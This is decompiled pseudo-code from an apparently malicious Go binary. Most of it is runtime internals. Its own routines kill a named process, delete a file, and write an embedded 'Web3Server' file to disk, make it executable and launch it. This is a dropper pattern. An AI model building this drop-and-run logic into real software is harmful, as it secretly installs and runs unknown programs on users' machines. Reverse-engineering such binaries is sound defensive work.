  auVar2 = pshufhw(auVar2,auVar2,0);
  auVar3 = aesenc(auVar2 ^ _DAT_0071fb40,auVar2 ^ _DAT_0071fb40);
  if (in_RCX < 0x10) {
    if (in_RCX == 0) {
      auVar2 = aesenc(auVar3,auVar3);
      return auVar2._0_8_;
    }
    if (((ulong)(in_RAX + 1) & 0xff0) == 0) {
      auVar2 = pshufb(*(undefined1 (*) [16])(in_RAX[-1] + in_RCX),
                      *(undefined1 (*) [16])(&DAT_0062d640 + in_RCX * 0x10));
    }
    else {
      auVar2 = *in_RAX & *(undefined1 (*) [16])(&DAT_0062d540 + in_RCX * 0x10);
    }
  }
  else {
    if (in_RCX != 0x10) {
      if (in_RCX < 0x21) {
        auVar2 = aesenc(auVar2 ^ _DAT_0071fb50,auVar2 ^ _DAT_0071fb50);
        auVar2 = *(undefined1 (*) [16])(in_RAX[-1] + in_RCX) ^ auVar2;
        auVar3 = aesenc(*in_RAX ^ auVar3,*in_RAX ^ auVar3);
        auVar4 = aesenc(auVar2,auVar2);
        auVar2 = aesenc(auVar3,auVar3);
        auVar3 = aesenc(auVar4,auVar4);
        auVar2 = aesenc(auVar2,auVar2);
        auVar3 = aesenc(auVar3,auVar3);
        return auVar2._0_8_ ^ auVar3._0_8_;
      }
      if (0x40 < in_RCX) {
        if (0x80 < in_RCX) {
          auVar4 = aesenc(auVar2 ^ _DAT_0071fb50,auVar2 ^ _DAT_0071fb50);
          auVar5 = aesenc(auVar2 ^ _DAT_0071fb60,auVar2 ^ _DAT_0071fb60);
          auVar6 = aesenc(auVar2 ^ _DAT_0071fb70,auVar2 ^ _DAT_0071fb70);
          auVar7 = aesenc(auVar2 ^ _DAT_0071fb80,auVar2 ^ _DAT_0071fb80);
          auVar8 = aesenc(auVar2 ^ _DAT_0071fb90,auVar2 ^ _DAT_0071fb90);
          auVar9 = aesenc(auVar2 ^ _DAT_0071fba0,auVar2 ^ _DAT_0071fba0);
          auVar2 = aesenc(auVar2 ^ _DAT_0071fbb0,auVar2 ^ _DAT_0071fbb0);
          auVar3 = *(undefined1 (*) [16])(in_RAX[-8] + in_RCX) ^ auVar3;
          auVar4 = *(undefined1 (*) [16])(in_RAX[-7] + in_RCX) ^ auVar4;
          auVar5 = *(undefined1 (*) [16])(in_RAX[-6] + in_RCX) ^ auVar5;
          auVar6 = *(undefined1 (*) [16])(in_RAX[-5] + in_RCX) ^ auVar6;
          auVar7 = *(undefined1 (*) [16])(in_RAX[-4] + in_RCX) ^ auVar7;
          auVar8 = *(undefined1 (*) [16])(in_RAX[-3] + in_RCX) ^ auVar8;
          auVar9 = *(undefined1 (*) [16])(in_RAX[-2] + in_RCX) ^ auVar9;
          auVar2 = *(undefined1 (*) [16])(in_RAX[-1] + in_RCX) ^ auVar2;
          uVar1 = in_RCX - 1 >> 7;
          do {
            auVar3 = aesenc(auVar3,auVar3);
            auVar4 = aesenc(auVar4,auVar4);
            auVar5 = aesenc(auVar5,auVar5);
            auVar6 = aesenc(auVar6,auVar6);
            auVar7 = aesenc(auVar7,auVar7);
            auVar8 = aesenc(auVar8,auVar8);
            auVar9 = aesenc(auVar9,auVar9);
            auVar2 = aesenc(auVar2,auVar2);
            auVar3 = aesenc(auVar3,*in_RAX);
            auVar4 = aesenc(auVar4,in_RAX[1]);
            auVar5 = aesenc(auVar5,in_RAX[2]);
            auVar6 = aesenc(auVar6,in_RAX[3]);
            auVar7 = aesenc(auVar7,in_RAX[4]);
            auVar8 = aesenc(auVar8,in_RAX[5]);
            auVar9 = aesenc(auVar9,in_RAX[6]);
            auVar2 = aesenc(auVar2,in_RAX[7]);
            in_RAX = in_RAX + 8;
            uVar1 = uVar1 - 1;
          } while (uVar1 != 0);
          auVar3 = aesenc(auVar3,auVar3);
          auVar4 = aesenc(auVar4,auVar4);
          auVar5 = aesenc(auVar5,auVar5);
          auVar6 = aesenc(auVar6,auVar6);
          auVar7 = aesenc(auVar7,auVar7);
          auVar8 = aesenc(auVar8,auVar8);
          auVar9 = aesenc(auVar9,auVar9);
          auVar10 = aesenc(auVar2,auVar2);
          auVar2 = aesenc(auVar3,auVar3);
          auVar3 = aesenc(auVar4,auVar4);
          auVar4 = aesenc(auVar5,auVar5);
          auVar5 = aesenc(auVar6,auVar6);
          auVar6 = aesenc(auVar7,auVar7);
          auVar7 = aesenc(auVar8,auVar8);
          auVar8 = aesenc(auVar9,auVar9);
          auVar9 = aesenc(auVar10,auVar10);
          auVar2 = aesenc(auVar2,auVar2);
          auVar3 = aesenc(auVar3,auVar3);
          auVar4 = aesenc(auVar4,auVar4);
          auVar5 = aesenc(auVar5,auVar5);
          auVar6 = aesenc(auVar6,auVar6);
          auVar7 = aesenc(auVar7,auVar7);
          auVar8 = aesenc(auVar8,auVar8);
          auVar9 = aesenc(auVar9,auVar9);
          return auVar2._0_8_ ^ auVar6._0_8_ ^ auVar4._0_8_ ^ auVar8._0_8_ ^
                 auVar3._0_8_ ^ auVar7._0_8_ ^ auVar5._0_8_ ^ auVar9._0_8_;
        }
        auVar4 = aesenc(auVar2 ^ _DAT_0071fb50,auVar2 ^ _DAT_0071fb50);
        auVar5 = aesenc(auVar2 ^ _DAT_0071fb60,auVar2 ^ _DAT_0071fb60);
        auVar6 = aesenc(auVar2 ^ _DAT_0071fb70,auVar2 ^ _DAT_0071fb70);
        auVar7 = aesenc(auVar2 ^ _DAT_0071fb80,auVar2 ^ _DAT_0071fb80);
        auVar8 = aesenc(auVar2 ^ _DAT_0071fb90,auVar2 ^ _DAT_0071fb90);
        auVar9 = aesenc(auVar2 ^ _DAT_0071fba0,auVar2 ^ _DAT_0071fba0);
        auVar2 = aesenc(auVar2 ^ _DAT_0071fbb0,auVar2 ^ _DAT_0071fbb0);
        auVar7 = *(undefined1 (*) [16])(in_RAX[-4] + in_RCX) ^ auVar7;
        auVar8 = *(undefined1 (*) [16])(in_RAX[-3] + in_RCX) ^ auVar8;
        auVar9 = *(undefined1 (*) [16])(in_RAX[-2] + in_RCX) ^ auVar9;
        auVar2 = *(undefined1 (*) [16])(in_RAX[-1] + in_RCX) ^ auVar2;
        auVar3 = aesenc(*in_RAX ^ auVar3,*in_RAX ^ auVar3);
        auVar4 = aesenc(in_RAX[1] ^ auVar4,in_RAX[1] ^ auVar4);
        auVar5 = aesenc(in_RAX[2] ^ auVar5,in_RAX[2] ^ auVar5);
        auVar6 = aesenc(in_RAX[3] ^ auVar6,in_RAX[3] ^ auVar6);
        auVar7 = aesenc(auVar7,auVar7);
        auVar8 = aesenc(auVar8,auVar8);
        auVar9 = aesenc(auVar9,auVar9);
        auVar10 = aesenc(auVar2,auVar2);
        auVar2 = aesenc(auVar3,auVar3);
        auVar3 = aesenc(auVar4,auVar4);
        auVar4 = aesenc(auVar5,auVar5);
        auVar5 = aesenc(auVar6,auVar6);
        auVar6 = aesenc(auVar7,auVar7);
        auVar7 = aesenc(auVar8,auVar8);
        auVar8 = aesenc(auVar9,auVar9);
        auVar9 = aesenc(auVar10,auVar10);
        auVar2 = aesenc(auVar2,auVar2);
        auVar3 = aesenc(auVar3,auVar3);
        auVar4 = aesenc(auVar4,auVar4);
        auVar5 = aesenc(auVar5,auVar5);
        auVar6 = aesenc(auVar6,auVar6);
        auVar7 = aesenc(auVar7,auVar7);
        auVar8 = aesenc(auVar8,auVar8);
        auVar9 = aesenc(auVar9,auVar9);
        return auVar2._0_8_ ^ auVar6._0_8_ ^ auVar4._0_8_ ^ auVar8._0_8_ ^
               auVar3._0_8_ ^ auVar7._0_8_ ^ auVar5._0_8_ ^ auVar9._0_8_;
      }
      auVar4 = aesenc(auVar2 ^ _DAT_0071fb50,auVar2 ^ _DAT_0071fb50);
      auVar5 = aesenc(auVar2 ^ _DAT_0071fb60,auVar2 ^ _DAT_0071fb60);
      auVar2 = aesenc(auVar2 ^ _DAT_0071fb70,auVar2 ^ _DAT_0071fb70);
      auVar5 = *(undefined1 (*) [16])(in_RAX[-2] + in_RCX) ^ auVar5;
      auVar2 = *(undefined1 (*) [16])(in_RAX[-1] + in_RCX) ^ auVar2;
      auVar3 = aesenc(*in_RAX ^ auVar3,*in_RAX ^ auVar3);
      auVar4 = aesenc(in_RAX[1] ^ auVar4,in_RAX[1] ^ auVar4);
      auVar5 = aesenc(auVar5,auVar5);
      auVar6 = aesenc(auVar2,auVar2);
      auVar2 = aesenc(auVar3,auVar3);
      auVar3 = aesenc(auVar4,auVar4);
      auVar4 = aesenc(auVar5,auVar5);
      auVar5 = aesenc(auVar6,auVar6);
      auVar2 = aesenc(auVar2,auVar2);
      auVar3 = aesenc(auVar3,auVar3);
      auVar4 = aesenc(auVar4,auVar4);
      auVar5 = aesenc(auVar5,auVar5);
      return auVar2._0_8_ ^ auVar4._0_8_ ^ auVar3._0_8_ ^ auVar5._0_8_;
    }
    auVar2 = *in_RAX;
  }
  auVar2 = aesenc(auVar2 ^ auVar3,auVar2 ^ auVar3);
  auVar2 = aesenc(auVar2,auVar2);
  auVar2 = aesenc(auVar2,auVar2);
  return auVar2._0_8_;
}

// ---- gcWriteBarrier @ 00480940 ----

void gcWriteBarrier(void)

{
  long lVar1;
  long in_R11;
  ulong uVar2;
  long unaff_R14;
  
  while( true ) {
    lVar1 = *(long *)(*(long *)(unaff_R14 + 0x30) + 0xd0);
    uVar2 = *(long *)(lVar1 + 0x2550) + in_R11;
    if (uVar2 <= *(ulong *)(lVar1 + 0x2558)) break;
    runtime.wbBufFlush();
  }
  *(ulong *)(lVar1 + 0x2550) = uVar2;
  return;
}

// ---- entry @ 00483ee0 ----
void entry(void)

{
  int *piVar1;
  undefined4 *puVar2;
  int iVar3;
  int iVar4;
  long in_FS_OFFSET;
  undefined4 unaff_retaddr;
  undefined1 auStack_10030 [65520];
  undefined8 uStack_40;
  undefined *puStack_38;
  undefined4 auStack_30 [2];
  undefined1 *puStack_28;
  undefined4 uStack_18;
  undefined1 *puStack_10;
  
  puStack_10 = &stack0x00000008;
  DAT_006ff948 = auStack_30;
  DAT_006ff940 = auStack_10030;
  piVar1 = (int *)cpuid_basic_info(0);
  iVar3 = piVar1[2];
  iVar4 = piVar1[3];
  if (*piVar1 != 0) {
    if (((piVar1[1] == 0x756e6547) && (iVar3 == 0x49656e69)) && (iVar4 == 0x6c65746e)) {
      DAT_0071f47f = 1;
    }
    puVar2 = (undefined4 *)cpuid_Version_info(1);
    _DAT_0071f4d4 = *puVar2;
    iVar3 = puVar2[2];
    iVar4 = puVar2[3];
  }
  DAT_006ff950 = DAT_006ff940;
  DAT_006ff958 = DAT_006ff940;
  uStack_18 = unaff_retaddr;
  if (DAT_006feee0 == (code *)0x0) {
    puStack_38 = (undefined *)0x480ede;
    runtime.settls(&DAT_00700780,puStack_10,iVar3,iVar4);
    *(undefined8 *)(in_FS_OFFSET + -8) = 0x123;
    if (DAT_00700780 != 0x123) {
      puStack_38 = (undefined *)0x480eff;
      runtime.abort();
    }
  }
  else {
    puStack_38 = (undefined *)0x480eb8;
    DAT_006ff948 = auStack_30;
    (*DAT_006feee0)(&DAT_006ff940,&LAB_004803a0,0,0);
    DAT_006ff950 = DAT_006ff940 + 0x3a0;
    DAT_006ff958 = DAT_006ff950;
  }
  *(undefined1 ***)(in_FS_OFFSET + -8) = &DAT_006ff940;
  DAT_00700700 = &DAT_006ff940;
  DAT_006ff970 = &DAT_00700700;
  puStack_38 = (undefined *)0x480f23;
  runtime.check();
  auStack_30[0] = uStack_18;
  puStack_28 = puStack_10;
  puStack_38 = (undefined *)0x480f39;
  runtime.args();
  puStack_38 = (undefined *)0x480f3e;
  runtime.osinit();
  puStack_38 = (undefined *)0x480f43;
  runtime.schedinit();
  puStack_38 = &DAT_00628860;
  uStack_40 = 0x480f50;
  runtime.newproc();
  puStack_38 = (undefined *)0x480f56;
  runtime.mstart();
  puStack_38 = (undefined *)0x480f5b;
  runtime.abort();
  return;
}

// ---- main.cleanFileAndProcess @ 004c4940 ----

void main.cleanFileAndProcess(void)

{
  char cVar1;
  long lVar2;
  long lVar3;
  short *psVar4;
  undefined8 extraout_RDX;
  long lVar5;
  long unaff_R14;
  bool bVar6;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime.morestack_noctxt();
  }
  os.Stat();
  lVar3 = DAT_006fefb8;
  cVar1 = os.underlyingErrorIs();
  if (cVar1 != '\0') {
    return;
  }
  DAT_0071f468 = 1;
  lVar2 = os.ReadFile();
  if (lVar3 != 0) {
    return;
  }
  runtime.slicebytetostring();
  lVar3 = strings.genSplit(1,0,extraout_RDX,&DAT_00628158,0xffffffffffffffff);
  for (; 0 < lVar2; lVar2 = lVar2 + -1) {
    lVar5 = *(long *)(lVar3 + 8);
    psVar4 = (short *)strings.TrimSpace();
    if (lVar5 == 0) {
      bVar6 = false;
    }
    else {
      if (lVar5 < 2) {
        bVar6 = false;
      }
      else {
        bVar6 = *psVar4 == 0x2123;
      }
      bVar6 = (bool)(bVar6 ^ 1);
    }
    if (bVar6) goto LAB_004c4a37;
    lVar3 = lVar3 + 0x10;
  }
  lVar5 = 0;
LAB_004c4a37:
  if (lVar5 == 0) {
    return;
  }
  internal_filepathlite.Base();
  if (lVar5 != 0) {
    main.killProcessByName();
    main.deleteFile();
    return;
  }
  return;
}

// ---- main.killProcessByName @ 004c4aa0 ----

void main.killProcessByName(void)

{
  long unaff_R14;
  undefined1 *local_28;
  undefined8 local_20;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime.morestack_noctxt();
  }
  local_20 = 2;
  local_28 = &DAT_004f2543;
  os_exec.Command(2,2,&DAT_004f2543,&local_28);
  os_exec.__Cmd_.Run();
  return;
}

// ---- main.deleteFile @ 004c4b20 ----

void main.deleteFile(void)

{
  char cVar1;
  long unaff_R14;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime.morestack_noctxt();
  }
  os.Stat();
  cVar1 = os.underlyingErrorIs(DAT_006fefb8,DAT_006fefb8,DAT_006fefb0,DAT_006fefb0);
  if (cVar1 != '\0') {
    return;
  }
  os.Remove();
  return;
}

// ---- main.releaseAndRunWeb3Server @ 004c4ba0 ----

undefined8 main.releaseAndRunWeb3Server(long param_1)

{
  undefined8 uVar1;
  long lVar2;
  undefined8 uVar3;
  undefined8 extraout_RDX;
  long unaff_R14;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime.morestack_noctxt();
  }
  uVar3 = 10;
  uVar1 = embed.FS.ReadFile();
  if (param_1 == 0) {
    lVar2 = os.WriteFile(&DAT_004f320f,uVar3,DAT_006fef60,uVar1,0x1ed,DAT_006fef68);
    if (lVar2 != 0) {
      return 0;
    }
    os.Chmod();
    os_exec.Command(0,0,extraout_RDX,0);
    os_exec.__Cmd_.Start();
    return 0;
  }
  return 0;
}
